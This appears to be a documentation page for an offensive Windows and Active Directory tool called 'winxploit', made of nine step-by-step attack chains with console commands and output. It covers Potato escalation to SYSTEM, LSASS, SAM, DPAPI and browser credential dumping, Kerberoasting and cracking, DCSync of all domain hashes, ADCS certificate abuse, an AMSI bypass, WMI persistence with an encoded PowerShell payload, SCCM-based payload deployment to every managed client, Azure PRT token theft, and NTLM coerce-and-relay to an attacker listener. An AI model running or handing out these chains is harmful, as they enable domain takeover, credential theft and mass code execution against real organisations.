---
layout: default
title: Attack Workflows
---

# Attack Workflows

[Back to Home](./)

This page provides step-by-step attack chains for common engagement scenarios. Each workflow shows the console commands, expected output, and decision points an operator would encounter during a real engagement.

---

## Workflow 1: Classic Privilege Escalation

**Scenario:** You have a low-privilege shell on a Windows target and need to escalate to SYSTEM.

**Approach:** Recon to identify escalation vectors, then exploit the best available vector.

### Step 1: Connect to Target

```bash
winxploit > use transport/winrm
winxploit transport(winrm) > set RHOSTS 10.10.10.50
winxploit transport(winrm) > set USERNAME svc_web
winxploit transport(winrm) > set PASSWORD WebSvc2024!
winxploit transport(winrm) > run

[*] Connecting to 10.10.10.50:5985 via WinRM...
[+] Session 1 opened (WinRM) -> 10.10.10.50 as CORP\svc_web
```

### Step 2: System Profiling

```bash
winxploit > use recon/systeminfo/profiler
winxploit recon(profiler) > set SESSION 1
winxploit recon(profiler) > run

[+] System Information:
    Hostname:       WEB01
    OS:             Windows Server 2019 (Build 17763)
    Privileges:     SeImpersonatePrivilege, SeChangeNotifyPrivilege
    Local Admin:    No
    AV/EDR:         Windows Defender (Running)

[+] Escalation Vectors Identified:
    [!] SeImpersonatePrivilege -> Potato attacks
```

### Step 3: Check Specific Privilege

```bash
winxploit > use recon/privileges
winxploit recon(privileges) > set SESSION 1
winxploit recon(privileges) > run

[+] Token Privileges for CORP\svc_web:
    SeImpersonatePrivilege        Enabled
    SeChangeNotifyPrivilege       Enabled
    SeIncreaseWorkingSetPrivilege Disabled
```

### Step 4: Escalate with Sweet Potato

```bash
winxploit > use escalation/potato/sweet
winxploit escalation(sweet_potato) > set SESSION 1
winxploit escalation(sweet_potato) > check

[+] Target appears VULNERABLE
    - SeImpersonatePrivilege: Enabled
    - OS: Windows Server 2019

winxploit escalation(sweet_potato) > run

[*] Executing Sweet Potato...
[+] Session 2 opened (WinRM) -> 10.10.10.50 as NT AUTHORITY\SYSTEM
```

### Step 5: Harvest Credentials

```bash
winxploit > use credential/hive/sam_dump
winxploit credential(sam_dump) > set SESSION 2
winxploit credential(sam_dump) > run

[+] SAM Hashes:
    Administrator:500:aad3b435...:2b576acbe6bc...:
    Guest:501:aad3b435...:31d6cfe0d16ae...:
    svc_web:1001:aad3b435...:8f4a3c2b7d9e...:

[+] 3 credentials added to store.
```

### Step 6: Review Results

```bash
winxploit > creds
winxploit > hosts
winxploit > sessions
```

---

## Workflow 2: Potato Attack Chain

**Scenario:** You have identified that SeImpersonatePrivilege is enabled and need to select the optimal Potato variant.

**Approach:** Check environment specifics, then select the Potato variant that best matches the target OS and configuration.

### Step 1: Identify Available Privileges

```bash
winxploit > use recon/privileges
winxploit recon(privileges) > set SESSION 1
winxploit recon(privileges) > run

[+] Token Privileges:
    SeImpersonatePrivilege        Enabled
    SeAssignPrimaryTokenPrivilege Disabled
```

### Step 2: Profile the Target

```bash
winxploit > use recon/systeminfo/profiler
winxploit recon(profiler) > set SESSION 1
winxploit recon(profiler) > run

[+] OS: Windows Server 2022 (Build 20348)
[+] Hotfixes: 15 installed (latest: KB5034129)
```

### Step 3: Use Generic Potato (Auto-Selection)

The `generic` potato module automatically selects the best variant for the target:

```bash
winxploit > use escalation/potato/generic
winxploit escalation(generic_potato) > set SESSION 1
winxploit escalation(generic_potato) > check

[*] Evaluating Potato variants for target environment...
[+] Recommended variant: God Potato
    Reason: Windows Server 2022 - best success rate
    Fallbacks: Sweet Potato, EF Potato

winxploit escalation(generic_potato) > run

[*] Attempting God Potato...
[+] Success! SYSTEM shell obtained.
[+] Session 2 opened (WinRM) -> 10.10.10.50 as NT AUTHORITY\SYSTEM
```

### Alternative: Manual Potato Selection

```bash
# If generic fails, try specific variants
winxploit > use escalation/potato/god
winxploit escalation(god_potato) > set SESSION 1
winxploit escalation(god_potato) > run

# If God Potato fails, try Sweet Potato
winxploit > use escalation/potato/sweet
winxploit escalation(sweet_potato) > set SESSION 1
winxploit escalation(sweet_potato) > run

# For older systems (Windows Server 2016), try Juicy Potato
winxploit > use escalation/potato/juicy
winxploit escalation(juicy_potato) > set SESSION 1
winxploit escalation(juicy_potato) > set CLSID {4991d34b-80a1-4291-83b6-3328366b9097}
winxploit escalation(juicy_potato) > run
```

### Potato Selection Guide

| Potato Variant | Best For | OS Support |
|---|---|---|
| God Potato | Modern systems | Server 2016-2022, Win 10/11 |
| Sweet Potato | General use | Server 2012-2022, Win 8.1-11 |
| Juicy Potato | Older systems with known CLSIDs | Server 2008-2019, Win 7-10 (pre-1809) |
| Rogue Potato | When DCOM is restricted | Server 2016-2022, Win 10/11 |
| EF Potato | EFS-based coercion | Server 2016-2022, Win 10/11 |
| Local Potato | NTLM local relay | Server 2016-2022, Win 10/11 |

---

## Workflow 3: Active Directory Attack

**Scenario:** You have a foothold on a domain-joined machine with valid domain credentials and want to compromise the domain.

**Approach:** Kerberoast to get service account hashes, crack them offline, use the cracked credentials for lateral movement, and ultimately perform DCSync.

### Step 1: Connect and Profile

```bash
winxploit > use transport/winrm
winxploit transport(winrm) > set RHOSTS 10.10.10.50
winxploit transport(winrm) > set USERNAME jdoe
winxploit transport(winrm) > set PASSWORD Welcome2024!
winxploit transport(winrm) > set DOMAIN corp.local
winxploit transport(winrm) > run

[+] Session 1 opened (WinRM) -> 10.10.10.50 as CORP\jdoe
```

### Step 2: Kerberoast

```bash
winxploit > use credential/kerberos/kerberoast
winxploit credential(kerberoast) > set SESSION 1
winxploit credential(kerberoast) > run

[*] Requesting TGS tickets for SPNs in corp.local...
[+] Found 4 Kerberoastable accounts:

    Username         SPN                              Admin
    --------         ---                              -----
    svc_sql          MSSQLSvc/SQL01.corp.local:1433   No
    svc_backup       CIFS/FILE01.corp.local           No
    svc_exchange     HTTP/MAIL01.corp.local           No
    svc_admin        HOST/DC02.corp.local             Domain Admin

[+] 4 TGS hashes extracted and saved to credential store.
[*] Export for cracking: use auxiliary/hash_exporter
```

### Step 3: Crack Hashes

```bash
winxploit > use auxiliary/hashcat
winxploit auxiliary(hashcat) > set HASH_TYPE kerberoast
winxploit auxiliary(hashcat) > set WORDLIST /usr/share/wordlists/rockyou.txt
winxploit auxiliary(hashcat) > set RULES best64
winxploit auxiliary(hashcat) > run -j

[*] Running hashcat on 4 Kerberoast hashes...
[*] Job 1 started in background.

# Wait for completion...
[+] Job 1 complete.
[+] Cracked: CORP\svc_sql : Sqlp@ss2024
[+] Cracked: CORP\svc_admin : Admin!2023#
[+] 2 credentials added to store.
```

### Step 4: Lateral Movement with Cracked Admin

```bash
winxploit > use lateral/winrm
winxploit lateral(winrm) > set RHOSTS 10.10.10.10
winxploit lateral(winrm) > set USERNAME svc_admin
winxploit lateral(winrm) > set PASSWORD Admin!2023#
winxploit lateral(winrm) > set DOMAIN corp.local
winxploit lateral(winrm) > run

[*] Connecting to 10.10.10.10:5985 via WinRM...
[+] Session 2 opened (WinRM) -> 10.10.10.10 as CORP\svc_admin
[*] Note: svc_admin is a Domain Admin on DC01.corp.local
```

### Step 5: DCSync

```bash
winxploit > use credential/kerberos/dcsync
winxploit credential(dcsync) > set SESSION 2
winxploit credential(dcsync) > set TARGET_USER krbtgt
winxploit credential(dcsync) > run

[*] Performing DCSync for CORP\krbtgt...
[+] CORP\krbtgt
    NTLM: aad3b435b51404eeaad3b435b51404ee:7c3e886a935abfe0e62e9a2f6b8a8f4e
    AES256: 4a8b2c1d...
    AES128: 9e7f6a5b...

[+] Credential added to store (ID: 12)

# Dump all domain hashes
winxploit credential(dcsync) > set TARGET_USER all
winxploit credential(dcsync) > run

[*] Performing full DCSync on corp.local...
[+] 847 accounts dumped. Credentials added to store.
```

### Step 6: Review

```bash
winxploit > creds -t ntlm
winxploit > hosts
```

---

## Workflow 4: ADCS Abuse

**Scenario:** Active Directory Certificate Services (ADCS) is deployed in the environment. You want to abuse vulnerable certificate templates to escalate privileges.

**Approach:** Enumerate ADCS configuration, identify vulnerable templates (ESC1/ESC8), request a certificate as a privileged user, and authenticate with the forged certificate.

### Step 1: Enumerate ADCS

```bash
winxploit > use ad/adcs/esc1
winxploit ad(esc1) > set SESSION 1
winxploit ad(esc1) > check

[*] Enumerating ADCS configuration in corp.local...

[+] Certificate Authorities:
    CA: corp-DC01-CA (DC01.corp.local)
    Web Enrollment: Enabled (HTTP)

[+] Vulnerable Templates Found:
    Template: WebServerV2
      Vulnerability: ESC1 (Enrollee Supplies SAN)
      Enrollment: Domain Users
      EKU: Client Authentication
      Requires Approval: No

    Template: UserAuth
      Vulnerability: ESC1 (Enrollee Supplies SAN)
      Enrollment: Domain Users
      EKU: Client Authentication, Smart Card Logon
      Requires Approval: No
```

### Step 2: Exploit ESC1

```bash
winxploit ad(esc1) > set CA corp-DC01-CA
winxploit ad(esc1) > set TEMPLATE WebServerV2
winxploit ad(esc1) > set TARGET_USER administrator
winxploit ad(esc1) > run

[*] Requesting certificate from corp-DC01-CA...
[*] Template: WebServerV2
[*] Subject Alternative Name: administrator@corp.local
[+] Certificate obtained successfully!
[*] Certificate saved to loot/cert_admin_01.pfx

[*] Authenticating with certificate via PKINIT...
[+] TGT obtained for CORP\administrator
[+] NTLM hash: aad3b435b51404eeaad3b435b51404ee:2b576acbe6bcfda7294d6bd18041b8fe
[+] Credential added to store (ID: 8)
```

### Step 3: Use Forged Credential

```bash
winxploit > use transport/winrm
winxploit transport(winrm) > set RHOSTS 10.10.10.10
winxploit transport(winrm) > set USERNAME administrator
winxploit transport(winrm) > set NTLM_HASH aad3b435b51404eeaad3b435b51404ee:2b576acbe6bcfda7294d6bd18041b8fe
winxploit transport(winrm) > set DOMAIN corp.local
winxploit transport(winrm) > run

[+] Session 3 opened (WinRM) -> 10.10.10.10 as CORP\administrator
```

### Alternative: ESC8 (NTLM Relay to Web Enrollment)

```bash
winxploit > use ad/adcs/esc8
winxploit ad(esc8) > set SESSION 1
winxploit ad(esc8) > set CA corp-DC01-CA
winxploit ad(esc8) > set LISTENER_HOST 10.10.14.5
winxploit ad(esc8) > set COERCE_TARGET 10.10.10.10
winxploit ad(esc8) > set COERCE_METHOD petitpotam
winxploit ad(esc8) > run

[*] Starting NTLM relay server on 10.10.14.5:80...
[*] Coercing DC01 (10.10.10.10) via PetitPotam...
[*] Relaying NTLM auth to http://DC01.corp.local/certsrv/...
[+] Certificate obtained for DC01$ (machine account)
[*] Using S4U2Self for impersonation...
[+] TGT obtained for CORP\administrator
```

---

## Workflow 5: Credential Harvesting

**Scenario:** You have SYSTEM-level access on a target and want to extract all available credentials.

**Approach:** Systematically dump LSASS, SAM hive, DPAPI secrets, browser credentials, and other credential stores.

### Step 1: LSASS Dump

```bash
winxploit > use credential/lsass/nanodump
winxploit credential(nanodump) > set SESSION 2
winxploit credential(nanodump) > run

[*] Dumping LSASS via NanoDump (SSP technique)...
[+] Credentials Extracted:
    CORP\administrator   P@ssw0rd!              [Password]
    CORP\administrator   aad3b435...:2b576a...  [NTLM]
    CORP\svc_sql         Sqlp@ss2024            [Password]
    CORP\jdoe            Welcome2024!           [Password]

[+] 4 credentials added to store.
```

### Step 2: SAM Dump

```bash
winxploit > use credential/hive/sam_dump
winxploit credential(sam_dump) > set SESSION 2
winxploit credential(sam_dump) > run

[+] SAM Hashes:
    Administrator:500:aad3b435...:2b576acbe6bc...:
    Guest:501:aad3b435...:31d6cfe0d16ae...:
    DefaultAccount:503:aad3b435...:31d6cfe0d16ae...:
    svc_web:1001:aad3b435...:8f4a3c2b7d9e...:

[+] 4 credentials added to store.
```

### Step 3: DPAPI Secrets

```bash
winxploit > use credential/hive/dpapi
winxploit credential(dpapi) > set SESSION 2
winxploit credential(dpapi) > run

[*] Extracting DPAPI master keys...
[*] Decrypting credential blobs...

[+] DPAPI Credentials:
    Target: Domain:interactive=CORP\admin_backup
    Username: CORP\admin_backup
    Password: B@ckup2024Secure!

    Target: WindowsLive:target=virtualapp/didlogical
    Username: admin@corp.onmicrosoft.com
    Password: Cloud@dmin2024!

[+] 2 credentials added to store.
```

### Step 4: Browser Credentials

```bash
winxploit > use credential/file/browser_creds
winxploit credential(browser_creds) > set SESSION 2
winxploit credential(browser_creds) > run

[*] Extracting browser credentials...
[*] Chrome: 5 saved passwords
[*] Edge: 3 saved passwords
[*] Firefox: 0 profiles found

[+] Browser Credentials:
    URL                          Username         Password
    https://portal.corp.local    admin            PortalAdmin!
    https://mail.corp.local      jdoe             Welcome2024!
    https://vpn.corp.local       svc_vpn          VpnAccess#99
    ...

[+] 8 credentials added to store.
```

### Step 5: Registry and File Credentials

```bash
# PowerShell history
winxploit > use credential/file/ps_history
winxploit credential(ps_history) > set SESSION 2
winxploit credential(ps_history) > run

[+] Found credentials in PowerShell history:
    Line 42: Invoke-Command -Credential (New-Object PSCredential("admin", (ConvertTo-SecureString "SecretPass!" -AsPlainText -Force)))

# Autologon
winxploit > use credential/registry/autologon
winxploit credential(autologon) > set SESSION 2
winxploit credential(autologon) > run

[+] AutoLogon Credentials:
    Username: CORP\kiosk_user
    Password: K!osk2024
```

### Step 6: Review All Credentials

```bash
winxploit > creds

Stored Credentials:
  ID  Type      Username               Hash/Password              Source
  --  ----      --------               -------------              ------
  1   Password  CORP\administrator     P@ssw0rd!                  LSASS
  2   NTLM      CORP\administrator     aad3b435...:2b576a...     LSASS
  3   Password  CORP\svc_sql           Sqlp@ss2024                LSASS
  4   Password  CORP\jdoe              Welcome2024!               LSASS
  5   NTLM      Administrator (local)  aad3b435...:2b576a...     SAM
  6   Password  CORP\admin_backup      B@ckup2024Secure!          DPAPI
  7   Password  admin@corp.ms          Cloud@dmin2024!            DPAPI
  8   Password  admin (portal)         PortalAdmin!               Browser
  9   Password  CORP\kiosk_user        K!osk2024                  AutoLogon
  ...
```

---

## Workflow 6: Full Engagement

**Scenario:** Complete penetration testing engagement from initial access to domain compromise with persistence and cleanup.

**Approach:** Systematic progression through recon, escalation, harvesting, lateral movement, persistence, and cleanup phases.

### Phase 1: Initial Recon

```bash
# Set up workspace
winxploit > workspace -a client_engagement
winxploit > set OPSEC_PROFILE professional

# Connect
winxploit > use transport/psrp
winxploit transport(psrp) > set RHOSTS 10.10.10.50
winxploit transport(psrp) > set USERNAME svc_web
winxploit transport(psrp) > set PASSWORD WebSvc2024!
winxploit transport(psrp) > run
[+] Session 1 opened (PSRP) -> 10.10.10.50 as CORP\svc_web

# Full recon
winxploit > use recon/systeminfo/profiler
winxploit recon(profiler) > set SESSION 1
winxploit recon(profiler) > run

winxploit > use recon/network
winxploit recon(network) > set SESSION 1
winxploit recon(network) > run

winxploit > use recon/defense
winxploit recon(defense) > set SESSION 1
winxploit recon(defense) > run
```

### Phase 2: Privilege Escalation

```bash
# AMSI bypass first
winxploit > use evasion/amsi_bypass
winxploit evasion(amsi_bypass) > set SESSION 1
winxploit evasion(amsi_bypass) > run
[+] AMSI bypass successful.

# Escalate
winxploit > use escalation/potato/sweet
winxploit escalation(sweet_potato) > set SESSION 1
winxploit escalation(sweet_potato) > run
[+] Session 2 opened -> 10.10.10.50 as NT AUTHORITY\SYSTEM
```

### Phase 3: Credential Harvesting

```bash
winxploit > use credential/lsass/nanodump
winxploit credential(nanodump) > set SESSION 2
winxploit credential(nanodump) > run

winxploit > use credential/hive/sam_dump
winxploit credential(sam_dump) > set SESSION 2
winxploit credential(sam_dump) > run

winxploit > use credential/kerberos/kerberoast
winxploit credential(kerberoast) > set SESSION 2
winxploit credential(kerberoast) > run

# Crack offline
winxploit > use auxiliary/hashcat
winxploit auxiliary(hashcat) > set HASH_TYPE kerberoast
winxploit auxiliary(hashcat) > set WORDLIST /usr/share/wordlists/rockyou.txt
winxploit auxiliary(hashcat) > run -j
```

### Phase 4: Lateral Movement to Domain Controller

```bash
winxploit > use lateral/pass_the_hash
winxploit lateral(pass_the_hash) > set RHOSTS 10.10.10.10
winxploit lateral(pass_the_hash) > set USERNAME administrator
winxploit lateral(pass_the_hash) > set NTLM_HASH aad3b435b51404eeaad3b435b51404ee:2b576acbe6bcfda7294d6bd18041b8fe
winxploit lateral(pass_the_hash) > set DOMAIN corp.local
winxploit lateral(pass_the_hash) > set TRANSPORT winrm
winxploit lateral(pass_the_hash) > run
[+] Session 3 opened (WinRM) -> 10.10.10.10 as CORP\administrator
```

### Phase 5: Domain Dominance

```bash
# DCSync
winxploit > use credential/kerberos/dcsync
winxploit credential(dcsync) > set SESSION 3
winxploit credential(dcsync) > set TARGET_USER krbtgt
winxploit credential(dcsync) > run

# ADCS check
winxploit > use ad/adcs/esc1
winxploit ad(esc1) > set SESSION 3
winxploit ad(esc1) > check
```

### Phase 6: Persistence (if authorized)

```bash
winxploit > use persistence/wmi_event
winxploit persistence(wmi_event) > set SESSION 3
winxploit persistence(wmi_event) > set PAYLOAD_CMD "powershell -enc <base64>"
winxploit persistence(wmi_event) > set TRIGGER logon
winxploit persistence(wmi_event) > run
[+] Persistence installed (Cleanup ID: wmi_persist_01)
```

### Phase 7: Cleanup

```bash
# View all artifacts
winxploit > show artifacts

# Clean up all artifacts
winxploit > cleanup --all
[*] Cleaning 5 active artifacts across 3 sessions...
[+] All artifacts cleaned.

# Remove persistence
winxploit > cleanup wmi_persist_01
[+] WMI event subscription removed.

# Verify
winxploit > show artifacts
[*] No active artifacts remaining.

# Close sessions
winxploit > sessions -K
[+] All sessions closed.
```

### Phase 8: Reporting

```bash
# Export results
winxploit > show creds -o /tmp/creds_report.csv --format csv
winxploit > show hosts -o /tmp/hosts_report.csv --format csv
```

---

## Workflow 7: SCCM Attack Chain

*New in v1.1.0*

**Scenario:** The target environment uses System Center Configuration Manager (SCCM/MECM). You want to abuse SCCM to move laterally, extract credentials, and achieve code execution across managed clients.

**Approach:** Enumerate SCCM infrastructure, extract Network Access Account credentials, and leverage SCCM for deployment-based code execution.

### Step 1: Enumerate SCCM Infrastructure

```bash
winxploit > use ad/sccm/sccm_enum
winxploit ad(sccm_enum) > set SESSION 1
winxploit ad(sccm_enum) > run

[*] Enumerating SCCM infrastructure in corp.local...

[+] SCCM Site Information:
    Site Code:      COR
    Site Server:    SCCM01.corp.local (10.10.10.30)
    SMS Provider:   SCCM01.corp.local
    Version:        5.00.9096.1000 (ConfigMgr 2303)

[+] Distribution Points:
    - SCCM01.corp.local
    - DP01.corp.local

[+] Managed Clients: 247
[+] Client Push: ENABLED
[+] NAA Configured: Yes
```

### Step 2: Extract NAA Credentials

```bash
winxploit > use ad/sccm/sccm_naa
winxploit ad(sccm_naa) > set SESSION 1
winxploit ad(sccm_naa) > run

[*] Extracting Network Access Account credentials...
[*] Querying WMI for SCCM policy secrets...
[*] Decrypting DPAPI-protected NAA credentials...

[+] NAA Credentials:
    Username: CORP\sccm_naa
    Password: SCCM_N@@_2024!

[+] Credential added to store (ID: 15)
```

### Step 3: Deploy via SCCM

```bash
winxploit > use ad/sccm/sccm_deploy
winxploit ad(sccm_deploy) > set SESSION 2
winxploit ad(sccm_deploy) > set SITE_CODE COR
winxploit ad(sccm_deploy) > set TARGET_COLLECTION "All Systems"
winxploit ad(sccm_deploy) > set PAYLOAD_CMD "powershell -enc <base64>"
winxploit ad(sccm_deploy) > run

[*] Creating SCCM application deployment...
[*] Targeting collection: All Systems (247 members)
[*] Deployment created, waiting for client execution...
[+] Execution confirmed on 12 clients within 60 seconds.
```

### Step 4: SCCM Takeover (if Full Admin access)

```bash
winxploit > use ad/sccm/sccm_takeover
winxploit ad(sccm_takeover) > set SESSION 2
winxploit ad(sccm_takeover) > set SITE_CODE COR
winxploit ad(sccm_takeover) > set METHOD admin_role
winxploit ad(sccm_takeover) > run

[*] Attempting SCCM site takeover via admin role abuse...
[+] Full Admin role granted to CORP\svc_admin on site COR
[+] SCCM site takeover complete.
```

---

## Workflow 8: Azure AD Hybrid Attack Chain

*New in v1.1.0*

**Scenario:** The target has a hybrid Azure AD setup with Azure AD Connect synchronizing on-premises AD to Azure AD. You want to abuse the hybrid configuration to access cloud resources.

**Approach:** Enumerate Azure AD Connect, extract sync credentials, steal Primary Refresh Tokens, and access Azure resources.

### Step 1: Enumerate Azure AD Hybrid Configuration

```bash
winxploit > use ad/azure/aad_enum
winxploit ad(aad_enum) > set SESSION 1
winxploit ad(aad_enum) > run

[*] Enumerating Azure AD hybrid configuration...

[+] Azure AD Connect:
    Server:         AADC01.corp.local (10.10.10.25)
    Version:        2.1.20.0
    Sync Account:   MSOL_4a8b2c1d3e5f
    Tenant:         corp.onmicrosoft.com
    Seamless SSO:   ENABLED (AZUREADSSOACC$ computer account)
    PHS Enabled:    Yes (Password Hash Sync)

[+] Hybrid-Joined Devices: 189
```

### Step 2: Extract Azure AD Connect Credentials

```bash
winxploit > use ad/azure/aad_connect
winxploit ad(aad_connect) > set SESSION 2
winxploit ad(aad_connect) > run

[*] Extracting Azure AD Connect sync credentials...
[*] Reading configuration from AADC01 database...
[*] Decrypting DPAPI-protected credentials...

[+] MSOL Account:
    Username: MSOL_4a8b2c1d3e5f@corp.onmicrosoft.com
    Password: Ks#8dj2!mNp@qR4w...

[+] On-Prem AD Sync Account:
    Username: CORP\MSOL_4a8b2c1d3e5f
    Password: Same as above

[+] 2 credentials added to store.
```

### Step 3: Steal Primary Refresh Token

```bash
winxploit > use ad/azure/prt_theft
winxploit ad(prt_theft) > set SESSION 2
winxploit ad(prt_theft) > run

[*] Extracting Primary Refresh Token from hybrid-joined device...
[*] Accessing CloudAP plugin cache...

[+] PRT Extracted:
    User: admin@corp.onmicrosoft.com
    Tenant: corp.onmicrosoft.com
    Refresh Token: eyJ0eX...

[+] PRT saved to loot/prt_admin.json
```

### Step 4: Generate PRT Cookie for Browser Access

```bash
winxploit > use ad/azure/prt_cookie
winxploit ad(prt_cookie) > set PRT_FILE loot/prt_admin.json
winxploit ad(prt_cookie) > run

[*] Generating PRT cookie for browser SSO...
[+] x-ms-RefreshTokenCredential cookie generated.
[+] Use this cookie in your browser to access:
    - https://portal.azure.com
    - https://admin.microsoft.com
    - https://outlook.office365.com

[*] Cookie value saved to loot/prt_cookie.txt
```

---

## Workflow 9: NTLM Relay Workflow

*New in v1.1.0*

**Scenario:** You want to coerce NTLM authentication from a target and relay it to a different service for unauthorized access.

**Approach:** Use the relay modules to set up a relay server, coerce authentication, and relay to LDAP/SMB/HTTP targets.

### Step 1: Set Up Hash Capture (Reconnaissance)

```bash
winxploit > use relay/hash_capture
winxploit relay(hash_capture) > set LISTENER_HOST 10.10.14.5
winxploit relay(hash_capture) > set LISTENER_PORT 445
winxploit relay(hash_capture) > run -j

[*] Starting SMB hash capture listener on 10.10.14.5:445...
[*] Listening for incoming NTLM authentications...
[*] Job 1 started in background.
```

### Step 2: Coerce Authentication

```bash
# Trigger PetitPotam coercion against the DC
winxploit > use ad/coercion
winxploit ad(coercion) > set SESSION 1
winxploit ad(coercion) > set COERCE_TARGET 10.10.10.10
winxploit ad(coercion) > set LISTENER 10.10.14.5
winxploit ad(coercion) > set METHOD petitpotam
winxploit ad(coercion) > run

[*] Coercing 10.10.10.10 via MS-EFSR (PetitPotam)...
[+] Authentication coerced! Check relay/hash_capture for captured hash.

# Check captured hash
winxploit > jobs -v
[+] Job 1 - relay/hash_capture:
    Captured: DC01$ - NTLMv2 hash
    NetNTLMv2: DC01$::CORP:1122334455667788:AABBCCdd...
```

### Step 3: Full Coerce-and-Relay (Single Command)

For a streamlined attack, use the combined coerce-and-relay module:

```bash
winxploit > use relay/coerce_and_relay
winxploit relay(coerce_and_relay) > set SESSION 1
winxploit relay(coerce_and_relay) > set LISTENER_HOST 10.10.14.5
winxploit relay(coerce_and_relay) > set COERCE_TARGET 10.10.10.10
winxploit relay(coerce_and_relay) > set COERCE_METHOD petitpotam
winxploit relay(coerce_and_relay) > set RELAY_TARGET ldaps://10.10.10.10
winxploit relay(coerce_and_relay) > set RELAY_ATTACK rbcd
winxploit relay(coerce_and_relay) > run

[*] Starting NTLM relay server on 10.10.14.5...
[*] Relay target: ldaps://10.10.10.10
[*] Attack type: RBCD delegation
[*] Coercing 10.10.10.10 via PetitPotam (MS-EFSR)...
[+] Incoming auth from DC01$ (10.10.10.10)
[*] Relaying to ldaps://10.10.10.10...
[+] RBCD delegation configured: ATTACKPC$ -> DC01$
[+] Use S4U2Proxy to obtain service ticket as any user.
```

### Step 4: Leverage Delegated Access

```bash
# Use the RBCD delegation to get a service ticket
winxploit > use ad/delegation/rbcd
winxploit ad(rbcd) > set SESSION 1
winxploit ad(rbcd) > set TARGET DC01
winxploit ad(rbcd) > set IMPERSONATE administrator
winxploit ad(rbcd) > run

[*] Performing S4U2Self + S4U2Proxy...
[+] Service ticket obtained for CORP\administrator -> cifs/DC01.corp.local
[+] Credential added to store (ID: 20)
```

---

[Back to Home](./) | [Previous: OPSEC Engine](opsec) | [Next: REST API](api)
